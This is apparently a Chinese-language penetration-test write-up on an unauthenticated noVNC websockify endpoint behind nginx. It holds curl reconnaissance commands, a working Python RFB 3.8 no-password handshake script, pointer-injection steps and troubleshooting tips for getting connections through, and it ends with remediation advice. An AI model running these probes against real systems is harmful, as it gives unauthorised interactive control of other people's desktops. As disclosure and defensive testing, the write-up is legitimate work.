# noVNC /vnc/websockify 零鉴权：匿名 WS 101 + RFB 3.8 无口令握手 + 指针可注入（多 vhost 同一桌面判定法）

## 0. 一句话结论

nginx 反代到 noVNC 的 `/vnc/websockify` 完全在后台鉴权中间件之外。无需任何 Cookie / Token / Authorization 即可：

1. 匿名读取 `/vnc/<entry>.html`（前端写明 `credentials:{password:""}`、注释 `Server is -nopw`、`rfb.viewOnly=false`）；
2. 匿名列举 `/vnc/` 目录并读到 `package.json`（`@novnc/novnc` 1.6.0）；
3. 完成 `101 Switching Protocols` WebSocket 升级；
4. 完成 RFB 3.8 握手：服务端只提供 `security type 1 = None`，`SecurityResult=0`，`ServerInit` 回吐分辨率与主机名；
5. **（本条新增）通过 `PointerEvent(type=5)` 真实驱动远端 X 指针**——坐标逐像素跟随、全帧 sha256 随之改变；
6. **（本条新增）用双向指针标记法可证明多个 vhost 入口背后是同一台 X server 的同一 display**。

等价于匿名拿到一台浏览器自动化宿主机的交互式桌面入口。

## 1. 前置条件

- 目标 HTTPS 可达；`/vnc/` 路径未被 IP 白名单 / SSO / Basic Auth 单独保护。
- 零账号、零 Cookie、零 Authorization（这是漏洞本体，不是前提）。
- curl 必须 `-k --noproxy '*'` 直连（本类目标经平台 mitm 代理常 TLS 握手失败，是常见假阴性）。
- WS/RFB 帧层需要 Python（原生 `ssl`/`socket` 或 `websocket-client`）；curl 只能看 101 响应头，不能完成二进制帧握手。
- 会话纪律：该后端常是**单客户端独占**，严格串行、会话间 ≥90s、每次结束发 WS close 帧。

## 2. 复现步骤

### 2.1 入口页与目录（curl，零凭据）

```bash
H='<HOST>'
curl -sk --noproxy '*' -D entry.hdr "https://$H/vnc/<entry>.html" -o entry.html -w '[%{http_code} %{size_download}B]\n'
grep -nE 'websockify|credentials|password|viewOnly|Server is' entry.html

curl -sk --noproxy '*' -D dir.hdr "https://$H/vnc/" -o dir.html -w '[%{http_code} %{size_download}B]\n'
curl -sk --noproxy '*' "https://$H/vnc/package.json" -w '\n[%{http_code}]\n'
```

命中判据：

- 入口页 → `200`，源码含 `new RFB(..., url, { credentials: { password: "" } })`、`rfb.viewOnly=false`、注释 `Server is -nopw`；
- `/vnc/` → `200` 且返回目录列举（`app/ core/ defaults.json <entry>.html include/ mandatory.json package.json utils/ vendor/ vnc.html vnc_lite.html`）；
- `/vnc/package.json` → `200`，`{"name":"@novnc/novnc","version":"1.6.0"}`。

### 2.2 WebSocket 升级（HTTP 层判据）

```http
GET /vnc/websockify HTTP/1.1
Host: <HOST>
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: <random16B base64>
Sec-WebSocket-Version: 13
Sec-WebSocket-Protocol: binary
Origin: https://<HOST>
```

不带任何 Cookie / Authorization。期望：

```http
HTTP/1.1 101 Switching Protocols
Server: nginx
Connection: upgrade
Upgrade: websocket
Sec-WebSocket-Accept: <valid>
Sec-WebSocket-Protocol: binary
```

### 2.3 RFB 3.8 握手

```bash
pip install websocket-client
python3 rfb_probe.py <HOST>
```

```python
#!/usr/bin/env python3
import ssl, struct, sys, websocket

HOST = sys.argv[1]
PATH = "/vnc/websockify"
ws = websocket.create_connection(
    f"wss://{HOST}{PATH}",
    sslopt={"cert_reqs": ssl.CERT_NONE, "check_hostname": False},
    subprotocols=["binary"],
    header=["User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0"],
    timeout=15,
)
print("upgrade ok, subprotocol =", ws.getsubprotocol())

def recv_bin():
    op, data = ws.recv_data()
    if op != 0x2:
        raise SystemExit(f"unexpected ws opcode {op}")
    return data

def send(b):
    ws.send_binary(b)

ver = recv_bin()
print("server version:", ver)
send(b"RFB 003.008\n")

st = recv_bin()
if st[:1] == b"\x00":                      # SecurityTypes 0 => 服务端拒绝并附原因
    raise SystemExit("server refused: " + st[1:].decode(errors="replace"))
cnt = st[0]
types = list(st[1:1 + cnt])
print("security types:", types)
if 1 not in types:
    raise SystemExit("None(1) not offered; 需要口令，停止，勿凭据强度验证")
send(b"\x01")                              # 选择 None

res = recv_bin()
code = struct.unpack("!I", res[:4])[0] if len(res) >= 4 else -1
print("SecurityResult:", code)
if code != 0:
    raise SystemExit("auth failed")

send(b"\x01")                              # ClientInit: shared=1
si = recv_bin()
w, h = struct.unpack("!HH", si[0:4])
pf = si[4:20]
name_len = struct.unpack("!I", si[20:24])[0]
name = si[24:24 + name_len].decode(errors="replace")
print(f"ServerInit: {w}x{h} name={name!r} bpp={pf[0]} depth={pf[1]} truecolor={pf[3]}")
```

命中判据（四点同时成立）：

1. WS 升级成功且 subprotocol = `binary`；
2. 服务端安全类型列表为 `[1]`（`01 01` = count=1, type=1=None）；
3. 选择 None 后 `SecurityResult=0`；
4. 收到 `ServerInit`，可读出 `width/height/name`（本例 1280x800、bpp=32 depth=24 truecolor=1、name 形如 `<hostname>:99`）。

### 2.4 阴性对照（不可省）

```bash
curl -sk --noproxy '*' -o /dev/null -w '/api/v1/admin/* -> %{http_code}\n' "https://$H/api/v1/admin/dashboard"
```

期望 `401`（本例文案「管理员登录已过期」）。这证明后台鉴权层本身正常，漏洞是 VNC 路径没有接入该中间件，而不是整站鉴权失效。

### 2.5 可交互判定：PointerEvent → 全帧哈希（**不要用增量帧**）

```python
# 帧序：SetPixelFormat(32/24/truecolor) → SetEncodings[Raw(0)]
#       → FramebufferUpdateRequest(type=3, incremental=0, 0,0,W,H) → 收满单个 W*H Raw rect
#       → PointerEvent(type=5, button_mask, x, y) → 再发一次全帧 FBUR
```

判据三连（缺一不可）：

1. 光标白色环 bbox 中心 = `(x+0.5, y+0.5)`（逐像素跟随）；
2. 全帧 Raw 的 sha256 与注入前不同；
3. 同一坐标重复注入结果稳定复现（排除噪声）。

实测样本（1280x800，全帧 Raw = 4,096,000B）：

| 动作 | bbox | 中心 | raw_sha256_16 |
|---|---|---|---|
| 基线（未注入） | [493,293,508,308] | (500.5,300.5) | 80cda0fcac0a6693 |
| PointerEvent(5,mask=0, 200,150) | [193,143,208,158] | (200.5,150.5) | ea602c0d1c790602 |
| PointerEvent(5,mask=0, 900,600) | [893,593,908,608] | (900.5,600.5) | 89e74b60c8097bd9 |

> 坑：若用 `incremental=1` 的增量帧，光标移动常落在增量矩形外，会得到"看起来没反应"的假阴性。**每次判定都发 `incremental=0` 的全帧请求。**

### 2.6 跨 vhost 同一桌面判定（双向指针标记法）

适用场景：同一套系统在多个域名/多个公网 IP 上各有一个 `/vnc/websockify` 入口。先别急着报「多台主机沦陷」，用指针状态做宿主级同一性判定：

1. **方向一**：A 入口注入 `PointerEvent(5,0,x1,y1)` → 全帧取图（记 bbox、raw sha256、PNG sha256）；
2. 静置 ≥90 秒；
3. 连 B 入口 `/vnc/websockify` 完成握手，**一个 PointerEvent 都不发**，直接全帧取图；
4. 若 bbox、raw_sha256_16、PNG sha256 **逐字节相同** → 两入口共享同一可变指针状态（同一台 X server 的同一 display）；
5. **方向二反向重做**（B 埋标 → 静置 → A 零输入取图），排除单向缓存/巧合。

实测：A=card 侧埋标 (17,783) → 96s 后 admin 侧零输入得 bbox=[10,776,25,791]、raw_sha256_16=0d71c075a2ccc1bd、PNG sha16=e5f0b82c956cc60f（逐字节相同）；反向 admin (1234,66) → 111s 后 card 侧零输入得 bbox=[1227,59,1242,74]、sha16=7a871a372144ae35、PNG sha16=49745a08ab7a93d0，24s 后二次取帧仍同值。

**结论口径**：这是「一套 VNC 后端 + 多个 vhost 入口」，不是「多台主机各自沦陷」。风险叙事应写成「单台被控桌面存在 N 个非预期入口，且其宿主机与主站业务共用」。

### 2.7 桌面实质与其余通道（照实交代边界）

- 画面：本例 13+2 张全帧均为 `nonblack_px=60 / distinct_colors=2`（空 root window + 16x16 白色空心光标环），无窗口管理器、任务栏、终端、浏览器。
- 键盘：`Ctrl+Alt+T`（KeyEvent 0xFFE3/0xFFE9/0x0074）、`Super`（0xFFEB）、桌面右键（mask=0x04 @640,400）三次操作后全帧 sha256 与操作前**逐字节相同** → 该 display 无 WM/无聚焦窗口，键盘通道空效。
- 剪贴板：发空 `ClientCutText`、发探针文本，并监听 `ServerCutText`（两侧累计 48s / 103s）→ 计数 0，未出现口令/Token/URL。
- 会话回收：每次发 WS close 帧并断 TCP，`ss -antp | grep -E '<ip>:443'` 过滤 TIME-WAIT 后为空。

## 3. 判据速查

| 观察 | 结论 |
|---|---|
| `/vnc/<entry>.html` 200 + `password:""` + `viewOnly=false` | 入口页匿名可读，客户端无口令且允许输入 |
| `/vnc/` 200 且目录列举 | 静态目录未收口（`package.json` 可确认 noVNC 版本） |
| `/vnc/websockify` 无凭据 101 | 反向代理层未做鉴权 |
| RFB security types = `01 01` + SecurityResult=0 | 服务端 VNC 无口令（None） |
| `ServerInit` 返回真实 width/height/name | 会话真实建立（不是空路由/假 101） |
| PointerEvent 后 bbox 中心 = (x+.5,y+.5) 且全帧 sha 变 | 指针注入真实生效，非只读桌面 |
| 两 vhost 零输入取帧 PNG sha256 逐字节相同 | 同一 X server 同一 display（多入口，非多主机） |
| 同 host `/api/v1/admin/*` 401 | 证明 VNC 在管理鉴权中间件之外 |

## 4. 常见失败原因

- **`/vnc/` 404**：路径/版本不同。改试 `/vnc/vnc.html`、`/vnc/vnc_lite.html`、`/vnc/websockify`；从首页/静态资源引用里找真实前缀。
- **入口页 200 但没有 `websockify`**：目标用别的 WS 路径（`/websockify`、`/novnc/websockify`），从页面 JS 的 `${location.host}/...` 拼接处取。
- **WS 升级 400 / 426**：缺 `Connection: Upgrade`、`Upgrade: websocket`、`Sec-WebSocket-Version: 13` 或 `Sec-WebSocket-Protocol: binary`；部分反代还要求 `Origin: https://<HOST>`。
- **101 后立即断开 / 读超时**：websockify 需要一个"泵"驱动。已验配方：101 之后先发一个 WS **ping 帧**（如 payload `"probe"`）再推进 RFB；读超时用空二进制帧驱动；用原生 `ssl`+`socket` 比 `websocket-client` 更可控。
- **握手卡在首帧**：有些实现要求客户端读超时后重试读，或先把 `RFB 003.008\n` 一次性发出再读。
- **指针看似无反应**：用了增量帧（见 2.5 的坑）；或屏幕未唤醒（先发全帧确认基线光标 bbox）。
- **RFB 安全类型是 `[2]`（VNC Authentication）**：有口令，停止，不要做口令强度验证；本条不成立。
- **`SecurityResult` 非 0**：口令错误或被拒，同样停止。
- **TLS 报错 / `000`**：走了 mitm 代理或证书链异常；统一 `-k --noproxy '*'`。仅 443 的 nginx 反代路径可达时，5900/5901/6080/6081 可能全关，不要因端口扫描失败放弃 `/vnc/websockify`。
- **第二个入口连不上**：单客户端独占后端 —— 前一会话没干净 close 会占坑；先确认无 ESTABLISHED 残留再连。

## 5. 影响与边界

- 影响：绕过后台登录体系，匿名获得浏览器自动化宿主机的**交互式**桌面控制通道（`viewOnly=false`，且已实测 PointerEvent 生效）。若该桌面承载管理后台/自动化账号，可进一步导致会话接管与业务数据读取。
- 边界：本轮验证到「指针可注入 + 画面可读 + 两个 vhost 同一桌面」；键盘与右键在该 display 上无效果，剪贴板为空，未取得任何账号或业务数据，未做文件修改/重启/数据导出。报告按「非预期远控入口 + 可交互」定级，不要写成「已控制服务器」。
- 多入口修正：不要把「多个 vhost 各自 200」误判为多台主机沦陷，按 2.6 做宿主同一性判定后再写结论。

## 6. 修复建议

- 把 `/vnc/` 整体接入后台鉴权中间件（与 `/api/v1/admin/*` 同一会话校验），并限制来源 IP；
- 为 VNC 设置强口令（不要 `-nopw`），或改用一次性 token 的 websockify；
- 关闭 `/vnc/` 目录列举，移除 `package.json` 等构建产物；
- websockify 只监听 127.0.0.1，由反代做鉴权后转发；
- 检查所有 vhost 模板，确保新入口不重复暴露同一后端。